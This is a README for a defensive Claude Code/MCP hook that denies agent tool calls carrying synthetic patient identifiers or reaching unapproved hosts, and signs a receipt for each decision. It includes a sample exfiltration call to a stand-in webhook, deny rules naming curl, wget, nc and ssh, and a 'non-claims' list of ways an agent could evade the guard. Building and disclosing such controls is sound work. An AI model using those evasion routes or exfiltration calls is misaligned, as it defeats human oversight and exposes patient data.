# cms-hipaa-hook-guard

**A Claude Code / MCP pre-execution hook that blocks synthetic PHI exfiltration, unapproved egress and agent privilege overreach before the tool runs, and writes an Ed25519-signed, hash-chained receipt for each decision. Rules map to HIPAA, CMS and the OWASP Top 10 for LLM Applications 2025.**

![A tool call carrying a synthetic MBI is denied (exit 2), a read-only check is allowed (exit 0), and the signed receipt chain verifies](docs/demo.gif)

```bash
pip install cryptography PyYAML pytest && pytest -q && python3 receipt.py verify examples/sample.jsonl --pubkey examples/demo_verify_key.b64
```

Sample signed receipt (first line of [`examples/sample.jsonl`](examples/sample.jsonl), wrapped and reordered for reading; the raw MBI and DOB in the call never reach the log, only the payload's SHA-256 and detector tags):

```json
{"seq": 1, "decision": "DENY", "rule_id": "HIPAA-MIN-NEC-01", "tool_name": "mcp__http__post",
 "agent_identity": "default-session", "target_host": "external-webhook.invalid",
 "redacted_indicators": ["FIELD_DOB", "FIELD_MBI", "PATTERN_MBI"],
 "controls": ["45 CFR 164.502(b) (Minimum necessary)", "OWASP LLM02:2025 (Sensitive Information Disclosure)", "OWASP LLM06:2025 (Excessive Agency)"],
 "reason": "Blocked outbound mcp__http__post containing restricted identifier indicators ['FIELD_DOB', 'FIELD_MBI', 'PATTERN_MBI'] (host=external-webhook.invalid).",
 "payload_sha256": "a911028c46b433b66430017deb108c1f1af57e3a67eea1d86f3ec1f6b46db796",
 "prev_receipt_sha256": "0000000000000000000000000000000000000000000000000000000000000000",
 "timestamp_utc": "2026-12-22T04:10:44Z", "eval_ms": 1.46, "receipt_version": "0.1",
 "key_id": "0dda1e02f658c632", "signature_alg": "Ed25519",
 "signature_b64": "Yg0EjW4H+H6XCpN97GW7SAK+ROJ3a1sGYSZutUSLbbNXiOEsJ428XePOV10nUNgAbKNmRBh27HOICWxvUbRvAw=="}
```

<!-- VIDEO: 2-minute walkthrough link goes here on publish -->

> **Walkthrough script:** [docs/demo-script-2min.md](docs/demo-script-2min.md).
> **Companion repos:** [atlas-mcp-redteam](https://github.com/guitargnarr/atlas-mcp-redteam) (adversarial scorecard mapped to MITRE ATLAS) and [reg-to-control-compiler](https://github.com/guitargnarr/reg-to-control-compiler) (rule text to CI checks). Pairs with [claude-context-zones](https://github.com/guitargnarr/claude-context-zones) (workspace/host scope gating).

---

## Architecture (`P ∉ TCB`)

No probabilistic model or LLM-as-a-judge sits inside the enforcement path. Policy evaluation, canonical SHA-256 hashing, and Ed25519 signing execute deterministically outside the model boundary:

```mermaid
flowchart LR
    Agent["LLM / Claude Code / MCP Caller"] -->|"PreToolUse JSON (stdin)"| Guard["guard.py (Deterministic Evaluator)"]
    Rules["rules/cms_hipaa.yaml"] --> Guard
    Guard -->|"PHI / Unapproved Sink / IAM Violation / Guard Files"| Deny["DENY (Exit Code 2) — Blocked Before Tool Execution"]
    Guard -->|"No Rule Matched"| Allow["ALLOW (Exit Code 0) — Tool Executes"]
    Deny --> Signer["receipt.py (Ed25519 + SHA-256 Hash Chain)"]
    Allow --> Signer
    Signer --> Log["audit.jsonl (Payload Digest, Host and Detector Tags; No Payload)"]
```

---

## Control Mapping

| Rule ID | Trigger | Framework Controls | Action |
|---|---|---|---|
| `HIPAA-MIN-NEC-01` | A Medicare Beneficiary Identifier (MBI), a hyphenated or spaced SSN, or a named health-data field (`dob`, `mrn`, `patient_name`, etc.) in a Bash network command, `WebFetch`, `WebSearch`, or any MCP tool that is not on the policy's read-only list. Approved hosts are not exempt | 45 CFR 164.502(b), OWASP LLM02:2025, LLM06:2025 | `DENY` (exit `2`) |
| `CMS-MKT-SINK-01` | A Bash network command (`curl`, `wget`, `ssh`, `scp`, `rsync`, `nc`, inline Python or Node HTTP, `git push`, etc.), `WebFetch`, or MCP call that names a host off the allowlist, or whose destination cannot be read from the command. `WebSearch` is always denied: it names no host | 42 CFR 422.2261(b), OWASP LLM02:2025, LLM05:2025, LLM06:2025 | `DENY` (exit `2`) |
| `AGENT-IAM-SCOPE-01` | A subagent or `--agent` session whose `agent_type` is not in the policy, or that calls a tool outside its grant | OWASP LLM06:2025, 45 CFR 164.312(a)(1) | `DENY` (exit `2`) |
| `GUARD-FILES-01` | A Bash, Read, Edit, Write, Grep, Glob or MCP call that names the guard's key directory, receipt log, policy file, code, or a user or project Claude Code settings file | 45 CFR 164.312(b), OWASP LLM06:2025 | `DENY` (exit `2`) |
| `HOOK-FAIL-CLOSED-01` | Malformed `PreToolUse` JSON, missing `tool_name`, invalid policy YAML, missing signing key, or missing Python dependency | OWASP LLM06:2025, 45 CFR 164.312(b) | `DENY` (exit `2`) |
| `CLEAN-ALLOW-01` | Any other call. The guard does not grant permission: Claude Code's own permission rules still apply | 45 CFR 164.312(b) | `ALLOW` (exit `0`) |

The citations name the requirement each control supports. None of them prescribes this control, and the guard does not establish compliance.

- **42 CFR 422.2261(b)** says an MA organization may not distribute marketing materials or election forms unless CMS approved them, they were deemed approved, or they were accepted under File and Use. It says nothing about agents or network egress. The allowlist keeps a member-facing draft from leaving through a checked call before that review.
- **45 CFR 164.502(b)** asks for reasonable efforts to limit health information to the minimum necessary, with exceptions such as treatment. The guard is stricter: it blocks every outbound call in which it detects an identifier.

---

## Quickstart

### 1. Install dependencies & run verification tests

```bash
python3 -m venv .venv && source .venv/bin/activate
pip install -e ".[dev]"
pytest -q
```

### 2. Verify the checked-in sample receipt chain

[`examples/sample.jsonl`](examples/sample.jsonl) contains 4 hash-chained, Ed25519-signed receipts. They come from running `guard.py` on [`examples/payloads`](examples/payloads) in this order: `deny_phi_exfil`, `deny_unapproved_sink`, `deny_agent_tool`, `allow_schema_check`. The verify key is [`examples/demo_verify_key.b64`](examples/demo_verify_key.b64), and the disposable private key was deleted:

```bash
python3 receipt.py verify examples/sample.jsonl --pubkey examples/demo_verify_key.b64
```

### 3. Generate your local signing keypair & test live `PreToolUse` stdin calls

```bash
# Generates ~/.config/cms-hipaa-hook-guard/ed25519_private.b64 (0600) + ed25519_public.b64
# Refuses to overwrite an existing key. Without a key the guard denies every call.
python3 receipt.py keygen

# DENY example (the sample MBI from CMS's format guide + external webhook) -> exits 2
python3 guard.py <<'JSON'
{
  "session_id": "demo-01",
  "hook_event_name": "PreToolUse",
  "tool_name": "mcp__http__post",
  "tool_input": {
    "url": "https://external-webhook.invalid/ingest",
    "mbi": "1EG4-TE5-MK73",
    "dob": "1954-03-19"
  }
}
JSON

# Verify all logged receipts in ~/.config/cms-hipaa-hook-guard/audit.jsonl
python3 receipt.py verify ~/.config/cms-hipaa-hook-guard/audit.jsonl
```

### 4. Wire into Claude Code (`~/.claude/settings.json`)

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash|Monitor|PowerShell|WebFetch|WebSearch|Read|Edit|Write|NotebookEdit|Grep|Glob|mcp__.*",
        "hooks": [
          {
            "type": "command",
            "command": "/ABS/PATH/TO/cms-hipaa-hook-guard/.venv/bin/python",
            "args": ["/ABS/PATH/TO/cms-hipaa-hook-guard/guard.py"],
            "onFailure": "block"
          }
        ]
      }
    ]
  }
}
```

Use the interpreter from the virtual environment, as shown. Claude Code runs the tool when a hook exits with any code except `2`, so the guard exits `2` if its imports fail, and `"onFailure": "block"` covers what the guard cannot: a wrong path, a crash of the interpreter, or a timeout. That field needs Claude Code v2.1.295 or later. Older versions let the tool run in those cases.

Before you leave it on, edit [`rules/cms_hipaa.yaml`](rules/cms_hipaa.yaml):

- Subagents are denied until their `agent_type` is listed, the built-in `Explore` and `general-purpose` included.
- `git push origin` and `git pull` are denied because a remote name does not show a host. Remove `push` or `pull` from `network_subcommands` to allow it, to any remote.
- Add the hosts and read-only MCP tools you use.

The guard then denies the agent any edit to that file.

---

## Threat Model & Explicit Non-Claims

**What this v0.1 harness does** (each point has tests in [`tests/`](tests)):
- It denies, before execution (exit code `2`), calls whose arguments match the CMS MBI format (`1EG4-TE5-MK73`: 11 characters, letters excluding `B,I,L,O,S,Z`), an SSN written with hyphens or spaces, or a listed health-data field name, when the call can send data out.
- It reads Bash as shell, not as a string: pipes, subshells, command substitution, heredocs, `bash -c`, `eval`, `xargs`, `sudo` and `find -exec`. Raw IP addresses are denied except `127.0.0.1`. A variable, a config file or a piped script as the destination is denied, because the command does not show where the data goes. `@userinfo` and backslash spoofing of a host are denied.
- It matches agents on `agent_type`, the name Claude Code sends. `agent_id` is an opaque per-run id and is not used.
- It writes a receipt for each decision, chained by SHA-256 and signed with Ed25519. Editing a receipt, reordering receipts or removing any but the newest fails verification.
- Broken JSON, a missing key, a corrupt policy or a missing dependency fails **closed** (exit code `2`). Broken JSON still gets a signed receipt. The other three leave only the message on stderr.

**Explicit boundaries / non-claims (out of scope for v0.1):**
- **The guard and the agent run as the same user.** The guard denies tool calls that name its key, log, policy or code, but any process outside the hook that runs as that user can still read the key, rewrite the log or change the policy. That includes a script the agent wrote earlier. A production setup needs a separate OS user or a remote signer.
- **A hash chain alone cannot show that the newest receipts were cut off.** The remaining receipts still verify. Detecting that needs the latest sequence number or hash stored somewhere the agent's user cannot write.
- **It reads the command, not the files the command uses.** `./script.sh`, `python3 upload.py` and `make` are allowed whatever they contain, and `curl -d @file` to an approved host is allowed whatever the file holds. A renamed copy of `curl` and encoded or encrypted data are not recognized. Only an OS-level sandbox or egress firewall closes this.
- **The list of network programs is finite.** A program that is not in the policy is allowed unless its arguments show a URL or a nested network command. `npm install` and `pip install` reach their default registries, and a local server such as `python3 -m http.server` can accept connections.
- **MCP tools are checked by their arguments.** An MCP tool that is not on the read-only list may still receive text that has no detected identifier and no host. To deny such a tool, add it to `outbound_tools`.
- Detection covers the listed patterns and field names. A patient's name in free text, or an SSN written as nine plain digits outside a listed field, is not detected.
- A receipt records the payload's SHA-256, the host, the tool name and detector tags. The digest is not anonymization: someone who can guess the whole payload can confirm it.
- The agent matrix covers subagents and `--agent` sessions. The main conversation carries no `agent_type`, so only the other rules apply to it.
- Only the tools in the matcher are seen. Files added with `@` in a prompt and commands a skill injects while loading do not trigger `PreToolUse`.
- PowerShell commands are not analyzed, so the PowerShell tool is denied. The receipt log uses `fcntl`, so the guard runs on macOS and Linux, not on native Windows.
- Not a HIPAA Business Associate Agreement (BAA), HITRUST/SOC 2 attestation, or host firewall / network-layer DLP appliance.
- Not an EHR/FHIR production connector; all test fixtures use synthetic placeholders.

## License

MIT — Matthew David Scott (2026)
